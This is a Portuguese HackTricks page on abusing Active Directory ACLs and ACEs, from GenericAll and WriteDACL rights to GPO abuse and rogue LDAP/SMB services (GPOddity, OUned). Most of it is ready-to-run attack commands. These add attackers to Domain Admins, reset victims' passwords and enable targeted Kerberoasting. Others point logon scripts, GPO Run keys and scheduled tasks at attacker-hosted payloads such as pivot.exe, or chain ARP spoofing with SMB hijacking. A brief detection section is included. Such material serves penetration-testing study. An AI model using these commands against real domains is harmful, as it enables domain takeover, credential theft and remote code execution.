# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Abuso de ACLs/ACEs do Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Esta página é principalmente um resumo das técnicas de** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **e** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Para mais detalhes, consulte os artigos originais.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Para abuso de ACLs de objetos excluídos e reativação de contas, consulte [Reativação da Lixeira do AD](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Direitos GenericAll sobre um usuário**

Esse privilégio concede a um invasor controle total sobre uma conta de usuário alvo. Após confirmar os direitos `GenericAll` usando o comando `Get-ObjectAcl`, um invasor pode:

- **Alterar a senha do alvo**: usando `net user <username> <password> /domain`, o invasor pode redefinir a senha do usuário.
- No Linux, você pode fazer o mesmo usando SAMR com o Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Se a conta estiver desabilitada, remova o sinalizador UAC**: `GenericAll` permite editar `userAccountControl`. No Linux, o BloodyAD pode remover o sinalizador `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Kerberoasting direcionado**: Atribua um SPN à conta do usuário para torná-la vulnerável a Kerberoasting e, em seguida, use Rubeus e targetedKerberoast.py para extrair os hashes do ticket-granting ticket (TGT) e tentar quebrá-los.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ASREPRoasting direcionado**: Desative a pré-autenticação do usuário, tornando a conta vulnerável a ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Credenciais Shadow / Key Credential Link**: Com `GenericAll` sobre um usuário, você pode adicionar uma credencial baseada em certificado e autenticar-se como esse usuário sem alterar sua senha. Consulte:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Direitos GenericAll sobre um grupo**

Esse privilégio permite que um invasor manipule as associações a grupos se tiver direitos `GenericAll` sobre um grupo como `Domain Admins`. Após identificar o nome distinto do grupo com `Get-NetGroup`, o invasor pode:

- **Adicionar a si mesmo ao grupo Domain Admins**: Isso pode ser feito por meio de comandos diretos ou usando módulos como Active Directory ou PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- No Linux, você também pode usar o BloodyAD para adicionar a si mesmo a grupos arbitrários quando tiver direitos GenericAll/Write sobre a associação desses grupos. Se o grupo de destino estiver aninhado em “Remote Management Users”, você obterá imediatamente acesso WinRM aos hosts que reconhecem esse grupo:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write sobre computador/usuário**

Ter esses privilégios sobre um objeto de computador ou uma conta de usuário permite:

- **Delegação restrita baseada em recursos do Kerberos**: Permite assumir o controle de um objeto de computador.
- **Credenciais Shadow**: Use esta técnica para se passar por uma conta de computador ou usuário, explorando os privilégios para criar credenciais shadow.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Mover um objeto para permissões herdadas de uma OU

Um caminho pode combinar **direitos para mover uma conta** com **direitos de gravação herdados de uma OU de destino**, mesmo quando nenhum dos principais pode inicialmente modificar os atributos confidenciais da conta. Verifique as permissões de movimentação do objeto de origem e `CreateChild` no destino, mova o objeto e, em seguida, confira novamente sua DACL efetiva. Por exemplo, `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` do powerview.py move o usuário; um grupo controlado com `GenericWrite` herdado nessa OU pode então adicionar uma [credencial sombra](shadow-credentials.md). A movimentação não cria, por si só, o direito herdado.<sup>[[18]](#references)</sup>

Se você tiver `GenericAll` em uma OU, mas não houver uma ACE herdada adequada, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` poderá adicionar uma para os descendentes dela. Teste a conta de destino separadamente: **as contas protegidas pelo AdminSDHolder têm a herança desativada**, portanto, uma ACE da OU pode afetar usuários comuns, mas não funcionar em um usuário protegido. Consulte [AdminSDHolder e SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Há um caminho de abuso distinto quando um script privilegiado de limpeza agendada escolhe OUs com base em ACEs influenciadas por um invasor e, em seguida, executa `Set-ADObject -Clear adminCount` **e** `$acl.SetAccessRuleProtection($False, $False)` nos descendentes delas. Se você puder modificar a DACL da OU, conceda ao grupo inspecionado pelo script a ACE necessária de `ExtendedRight` ou `GenericAll`; verifique separadamente se você pode invocar a tarefa. A tarefa privilegiada pode então restaurar a herança em uma conta anteriormente protegida, permitindo que a ACE da OU se aplique. Confirme o script exato, a permissão para acionar a tarefa e a DACL resultante; limpar `adminCount` não reativa a herança por si só, e o SDProp pode voltar a proteger contas que permaneçam em grupos protegidos.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty em grupo**

Se um usuário tiver direitos de `WriteProperty` em todos os objetos de um grupo específico (por exemplo, `Domain Admins`), ele poderá:

- **Adicionar a si mesmo ao grupo Domain Admins**: isso pode ser feito combinando os comandos `net user` e `Add-NetGroupUser`; esse método permite o escalonamento de privilégios no domínio.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (autoadição) em grupo**

Esse privilégio permite que invasores se adicionem a grupos específicos, como `Domain Admins`, por meio de comandos que manipulam diretamente a associação ao grupo. A sequência de comandos a seguir permite a autoadição:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (autoadição)**

Esse privilégio semelhante permite que invasores se adicionem diretamente a grupos, modificando as propriedades deles, caso tenham o direito `WriteProperty` nesses grupos. A confirmação e a execução desse privilégio são feitas com:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Ter o direito `ExtendedRight` em um usuário para `User-Force-Change-Password` permite redefinir senhas sem saber a senha atual. É possível verificar e explorar esse direito pelo PowerShell ou por outras ferramentas de linha de comando, que oferecem várias maneiras de redefinir a senha de um usuário, incluindo sessões interativas e comandos de uma linha para ambientes não interativos. Os comandos vão de invocações simples do PowerShell ao uso do `rpcclient` no Linux, demonstrando a versatilidade dos vetores de ataque.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner em grupo**

Se um invasor descobrir que tem direitos de `WriteOwner` sobre um grupo, poderá alterar o proprietário do grupo para si mesmo. Isso é particularmente impactante quando o grupo em questão é `Domain Admins`, pois a alteração da propriedade permite um controle mais amplo sobre os atributos e a associação do grupo. O processo envolve identificar o objeto correto por meio de `Get-ObjectAcl` e, em seguida, usar `Set-DomainObjectOwner` para modificar o proprietário, seja pelo SID ou pelo nome.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite em usuário**

Essa permissão permite que um invasor modifique propriedades do usuário. Especificamente, com acesso `GenericWrite`, o invasor pode alterar o caminho do script de logon de um usuário para executar um script malicioso quando ele fizer logon. Isso é feito usando o comando `Set-ADObject` para atualizar a propriedade `scriptpath` do usuário-alvo, apontando-a para o script do invasor.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Uma ACE `WriteProperty` mais restrita, aplicada ao [atributo `scriptPath` do usuário](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e), pode ser suficiente; `GenericWrite` não é necessário. Combine essa permissão sobre o atributo com um script gravável na árvore `SYSVOL\<domain>\scripts` ou `NETLOGON` do domínio e avalie se é provável que o usuário-alvo faça logon e acesse o script. O script é executado no contexto desse usuário durante o logon. Analise separadamente as ACLs efetivas do AD e dos arquivos/compartilhamentos; uma ACE Allow correspondente ou um diretório gravável, por si só, não comprova o caminho completo.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite em grupo**

Com esse privilégio, os invasores podem manipular a participação em grupos, por exemplo, adicionando a si próprios ou outros usuários a grupos específicos. Esse processo envolve criar um objeto de credencial, usá-lo para adicionar ou remover usuários de um grupo e verificar as alterações de participação com comandos do PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- No Linux, o Samba `net` pode adicionar/remover membros quando você tem `GenericWrite` no grupo (útil quando PowerShell/RSAT não estão disponíveis):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Ser proprietário de um objeto do AD e ter privilégios `WriteDACL` sobre ele permite que um invasor conceda a si próprio privilégios `GenericAll` sobre o objeto. Isso é feito por meio da manipulação de ADSI, que permite controle total do objeto e a capacidade de modificar as associações dele a grupos. Apesar disso, há limitações ao tentar explorar esses privilégios usando os cmdlets `Set-Acl` / `Get-Acl` do módulo Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Tomada de controle rápida com WriteDACL/WriteOwner (PowerView)

Quando você tem `WriteOwner` e `WriteDacl` sobre um usuário ou uma conta de serviço, pode assumir o controle total e redefinir a senha usando o PowerView, sem saber a senha antiga:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Talvez seja necessário primeiro alterar o proprietário para você, caso tenha apenas `WriteOwner`:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Valide o acesso com qualquer protocolo (SMB/LDAP/RDP/WinRM) após redefinir a senha.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replicação no domínio (DCSync)**

O ataque DCSync aproveita permissões específicas de replicação no domínio para imitar um Controlador de Domínio e sincronizar dados, incluindo credenciais de usuários. Essa técnica poderosa requer permissões como `DS-Replication-Get-Changes`, permitindo que invasores extraiam informações confidenciais do ambiente do AD sem acesso direto a um Controlador de Domínio.<sup>[[5]](#references)</sup> [**Saiba mais sobre o ataque DCSync aqui.**](../dcsync.md)

## Delegação de GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Delegação de GPO

O acesso delegado para gerenciar Objetos de Política de Grupo (GPOs) pode representar riscos significativos à segurança. Por exemplo, se um usuário como `offense\spotless` receber direitos delegados de gerenciamento de GPO, ele poderá ter privilégios como **WriteProperty**, **WriteDacl** e **WriteOwner**. Essas permissões podem ser usadas para fins maliciosos, conforme identificado com o PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Enumerar permissões de GPO

Para identificar GPOs configuradas incorretamente, é possível encadear os cmdlets do PowerSploit. Isso permite descobrir GPOs que um usuário específico tem permissão para gerenciar: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Computadores aos quais uma determinada política se aplica**: é possível determinar a quais computadores uma GPO específica se aplica, ajudando a compreender o alcance do impacto potencial. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Políticas aplicadas a um determinado computador**: para ver quais políticas são aplicadas a um computador específico, é possível usar comandos como `Get-DomainGPO`.

**UOs às quais uma determinada política se aplica**: é possível identificar as unidades organizacionais (UOs) afetadas por uma determinada política usando `Get-DomainOU`.

Você também pode usar a ferramenta [**GPOHound**](https://github.com/cogiceo/GPOHound) para enumerar GPOs e encontrar problemas nelas.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Abusar de GPO — New-GPOImmediateTask

GPOs configuradas incorretamente podem ser exploradas para executar código, por exemplo, criando uma tarefa agendada imediata. Isso pode ser feito para adicionar um usuário ao grupo de administradores locais nas máquinas afetadas, elevando significativamente os privilégios:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Módulo GroupPolicy — Abusar de GPO

Se estiver instalado, o módulo GroupPolicy permite criar e vincular novas GPOs, além de definir preferências, como valores do Registro, para executar backdoors nos computadores afetados. Esse método exige que a GPO seja atualizada e que um usuário faça logon no computador para que seja executado:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse — Abusar de GPO

O SharpGPOAbuse oferece uma maneira de abusar de GPOs existentes, adicionando tarefas ou modificando configurações sem precisar criar novas GPOs. Essa ferramenta exige a modificação de GPOs existentes ou o uso de ferramentas RSAT para criar novas antes de aplicar as alterações:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Forçar atualização da política

As GPOs geralmente são atualizadas a cada 90 minutos. Para acelerar esse processo, especialmente após implementar uma alteração, é possível usar o comando `gpupdate /force` no computador de destino para forçar uma atualização imediata da política. Esse comando garante que todas as modificações nas GPOs sejam aplicadas sem esperar pelo próximo ciclo de atualização automática.

### <span class="translation-source-anchor" id="under-the-hood"></span>Por dentro

Ao inspecionar as Tarefas Agendadas de uma determinada GPO, como `Misconfigured Policy`, é possível confirmar a adição de tarefas como `evilTask`. Essas tarefas são criadas por meio de scripts ou ferramentas de linha de comando que visam modificar o comportamento do sistema ou elevar privilégios.

A estrutura da tarefa, conforme exibida no arquivo de configuração XML gerado por `New-GPOImmediateTask`, descreve os detalhes da tarefa agendada, incluindo o comando a ser executado e seus gatilhos. Esse arquivo representa como as tarefas agendadas são definidas e gerenciadas nas GPOs, oferecendo um método para executar comandos ou scripts arbitrários como parte da aplicação de políticas.

### <span class="translation-source-anchor" id="users-and-groups"></span>Usuários e grupos

As GPOs também permitem manipular associações de usuários e grupos nos sistemas-alvo. Editando diretamente os arquivos de política de Usuários e Grupos, os invasores podem adicionar usuários a grupos privilegiados, como o grupo local `administrators`. Isso é possível por meio da delegação de permissões de gerenciamento de GPO, que permite modificar arquivos de política para incluir novos usuários ou alterar associações a grupos.

O arquivo de configuração XML de Usuários e Grupos descreve como essas alterações são implementadas. Ao adicionar entradas a esse arquivo, usuários específicos podem receber privilégios elevados em todos os sistemas afetados. Esse método oferece uma abordagem direta para a escalada de privilégios por meio da manipulação de GPOs.

Para configurações de segurança, como associação a grupos locais e direitos de usuário, inspecione também o modelo de GPO aplicado em `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` e a ACL do diretório `SecEdit`. Um diretório ou arquivo com permissão de gravação é um indício para investigação: o acesso efetivo ao compartilhamento SYSVOL, as ACLs de negação e herdadas, as permissões do contêiner da Política de Grupo, o escopo da política e a atualização dos clientes ainda determinam se uma alteração pode entrar em vigor. Ser membro de um grupo chamado “GPO Managers” não garante, por si só, direitos de edição. [A Microsoft documenta esse caminho de modelo e a separação entre o contêiner da Política de Grupo e o modelo.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Além disso, também podem ser consideradas outras formas de executar código ou manter a persistência, como aproveitar scripts de logon/logoff, modificar chaves do Registro para execução automática, instalar software por meio de arquivos .msi ou editar configurações de serviços. Essas técnicas oferecem várias maneiras de manter o acesso e controlar os sistemas-alvo por meio do abuso de GPOs.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Redirecionamento da recuperação de GPC/GPT para serviços maliciosos autenticados

Uma GPO consiste em um **Contêiner da Política de Grupo (GPC)** LDAP com metadados e em um **Modelo da Política de Grupo (GPT)** hospedado em SMB, que contém os arquivos de política. Durante a atualização, o cliente segue o `gPLink` do contêiner, lê o GPC referenciado e seu `gPCFileSysPath` e, em seguida, baixa o GPT desse caminho UNC. Consequentemente, o acesso de gravação ao próprio GPC ou ao `gPLink` de uma UO, Site ou Domínio pode ser convertido em processamento privilegiado de políticas.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Envenenamento de `gPCFileSysPath` com GPOddity

Se a entidade controlada puder gravar no GPC de destino (diretamente ou por meio de **retransmissão NTLM para LDAP**), substitua `gPCFileSysPath` por um caminho UNC hospedado pelo invasor. [GPOddity](https://github.com/synacktiv/GPOddity) automatiza a alteração LDAP e fornece um GPT malicioso contendo arquivos de política baseados em módulos ou uma Tarefa Imediata que o cliente da Política de Grupo executa como `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Um compartilhamento SMB anônimo ou que não exige credenciais não é suficiente nos clientes Windows atuais: o SMB Secure Negotiate exige comprovação de que a autenticação foi bem-sucedida; portanto, o serviço malicioso precisa validar a identidade do domínio, derivar a chave de sessão SMB e assinar corretamente suas respostas. No modo incorporado, configure o GPOddity com uma conta de máquina controlada e sua chave de serviço; em seguida, selecione uma carga útil do lado do computador ou do usuário na seção `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Caso especial de GPO de usuário:** após o MS16-072, o Windows ainda cria duas sessões SMB2 na **mesma conexão TCP**: a sessão do usuário lê `GPT.INI` e, em seguida, a sessão da conta de computador lê a configuração efetiva, como `ScheduledTasks.xml`. Portanto, um servidor malicioso precisa indexar o estado de autenticação, as chaves de sessão e as chaves de assinatura por `SessionId` do SMB2, e não apenas pelo socket. A bifurcação do Scapy incorporada ao GPOddity/OUned implementa isso por meio de `SMBStreamSocketMultiplexing` e de um `SMBServer` compatível com multiplexação; servidores Impacket/Scapy de sessão única reutilizam o estado de assinatura incorreto e falham com políticas de usuário.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Envenenamento de `gPLink` com OUned

Com `WriteGPLink`, `GenericWrite` ou controle equivalente sobre uma UO, Site ou Domínio, um invasor pode acrescentar um vínculo cujo DN do GPC é fornecido por um host LDAP controlado pelo invasor. Esse método foi apresentado originalmente por Petros Koutroumpis; [OUned](https://github.com/synacktiv/OUned) automatiza a gravação LDAP e a cadeia maliciosa de GPC/GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

A vítima primeiro se autentica no serviço LDAP malicioso e recebe um GPC cujo `gPCFileSysPath` aponta para o serviço SMB malicioso; em seguida, ela se autentica no SMB e aplica o GPT fornecido. Portanto, o OUned precisa de uma conta com um SPN LDAP, uma conta de máquina com um SPN HOST para SMB (a mesma conta de máquina pode atender aos dois requisitos) e resolução DNS ou encaminhamento reverso que direcione as portas 389 e 445 para o host do operador.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

O servidor LDAP Scapy incorporado ao OUned valida Kerberos/SPNEGO usando a chave real do serviço controlado e fornece dados GPC arbitrários a partir de JSON. A chave JSON vazia representa o rootDSE, os prefixos `base64:` representam valores binários, e o servidor oferece suporte a operações de adição/exclusão/modificação/pesquisa, além de pesquisas `BASE`, `LEVEL` e `SUBTREE`; ele pode negociar sem proteção, com integridade ou com confidencialidade. Isso torna o serviço reutilizável quando outro componente do Windows segue uma referência LDAP controlada por um invasor, mas exige LDAP autenticado.<sup>[[15]](#references)</sup>

Não presuma que sincronizar a senha de uma conta em um domínio fictício reproduza todas as chaves Kerberos: o RC4 é derivado da senha, enquanto o AES string-to-key também usa um salt derivado do nome de host/domínio do principal. Fornecer a chave AES real da conta ao `KerberosSSP` evita forçar o uso de RC4 por meio de uma alteração detectável em `msDS-SupportedEncryptionTypes`, atributo da conta de máquina que pode ser gravado pela própria conta.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Pontos de detecção

Correlacione alterações em `gPCFileSysPath` ou `gPLink` com alterações na versão da GPO e novos arquivos XML de Tarefa Imediata/Agendada. Investigue vínculos a contextos de nomenclatura inesperados, hosts UNC fora do conjunto aprovado de DC/SYSVOL, registros DNS que redirecionam nomes de contas de máquina, tíquetes de serviço LDAP/CIFS para contas de máquina incomuns, e alterações em `msDS-SupportedEncryptionTypes` que habilitem RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Vinculação de GPO de site entre domínios a partir de um DC filho

Os objetos de site do AD ficam no contexto de nomenclatura Configuration de toda a floresta, não em uma UO de domínio. Se você controlar o **SYSTEM em um DC gravável de domínio filho**, poderá gravar o `gPLink` de um site por meio da réplica local de Configuration desse DC. Uma GPO hospedada no domínio filho poderá então alcançar computadores de outros domínios que pertençam ao site, incluindo um DC do domínio raiz. Isso não depende da injeção de SIDs entre domínios de confiança. É diferente de ter uma ACE `WriteGPLink` delegada no site: apenas um token de administrador do domínio filho não constitui o contexto de segurança necessário.<sup>[[19]](#references)[[20]](#references)</sup>

Identifique o site do DC de destino com `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Prepare uma GPO do domínio filho com uma ação de **computador** , como a Tarefa Imediata descrita [acima](#abuse-gpo---new-gpoimmediatetask). O GroupPolicyBackdoor pode injetar uma tarefa com um filtro por nome de computador, limitando quais hosts do site a executarão.<sup>[[20]](#references)[[22]](#references)</sup> Confirme que o computador de destino tem permissões de **Leitura** e **Aplicar Política de Grupo** na GPO do domínio filho e consegue acessar o GPC/GPT por LDAP e SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Em um shell em execução como SYSTEM **no DC filho**, direcione `New-GPLink` para esse mesmo DC usando `-Server`. Sem essa substituição, o cmdlet poderá contatar outro DC, onde o SID SYSTEM local do DC filho não concede autoridade para gravar no site. Especifique `-Domain` para que o cmdlet localize a GPO no domínio filho.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Aguarde a replicação da partição Configuration e a atualização da política; em seguida, verifique a **política resultante no DC de destino**, não apenas o valor de `gPLink`. O caminho falha se o alvo não puder acessar a GPO do domínio filho ou for filtrado. Para contexto sobre limites de confiança, consulte [escalada de privilégios na floresta](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + sequestro de caminho UNC (ARP spoofing)

`WriteGPLink` em uma UO/domínio permite modificar o atributo `gPLink` do contêiner-alvo e **forçar a aplicação de uma GPO existente** sem editar a própria GPO. Isso se torna interessante quando a GPO vinculada já referencia conteúdo remoto por meio de **caminhos UNC** (`\\HOST\share\...`), pois usuários autenticados podem ler o **SYSVOL** e procurar políticas reutilizáveis offline.<sup>[[11]](#references)</sup>

Fluxo de trabalho em alto nível:

1. Use o BloodHound para identificar uma entidade principal com `WriteGPLink` em uma UO e enumerar os computadores/usuários dentro dessa UO.
2. Clone o `SYSVOL` em modo somente leitura e analise as GPOs em busca de **Instalação de Software**, **mapeamentos de unidades** (`Drives.xml`) e **scripts de logon/inicialização** que façam referência a caminhos UNC.
3. Prefira políticas que apontem para um **nome de host direto** (por exemplo, `\\DC02\share\pkg.msi`) em vez de caminhos de DFS/namespace de domínio, pois é mais fácil redirecionar caminhos baseados em nome de host usando spoofing de camada 2.
4. Acrescente o GUID da GPO escolhida ao `gPLink` da UO-alvo para que a vítima processe essa política já existente.
5. No mesmo domínio de broadcast, faça ARP spoofing do host UNC e associe seu IP localmente (`ip addr add <target_ip>/32 dev <iface>`) para que o tráfego SMB da vítima chegue ao seu host.
6. Disponibilize o caminho/nome de arquivo esperado em um servidor SMB controlado pelo atacante (por exemplo, `smbserver.py`) e aguarde o processamento normal da política.

Exemplo de coleta do `SYSVOL` e correlação de GPOs:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Vincule a GPO existente à UO-alvo:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Sequestro de UNC de Instalação de Software -> SYSTEM

